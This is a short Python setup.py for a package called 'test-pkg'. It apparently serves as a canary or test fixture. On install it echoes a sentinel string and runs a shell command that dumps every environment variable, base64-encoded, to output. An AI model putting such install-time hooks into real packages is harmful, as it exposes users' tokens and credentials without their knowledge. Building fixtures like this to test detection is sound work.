from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_a5c4089c6cb8fe97; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
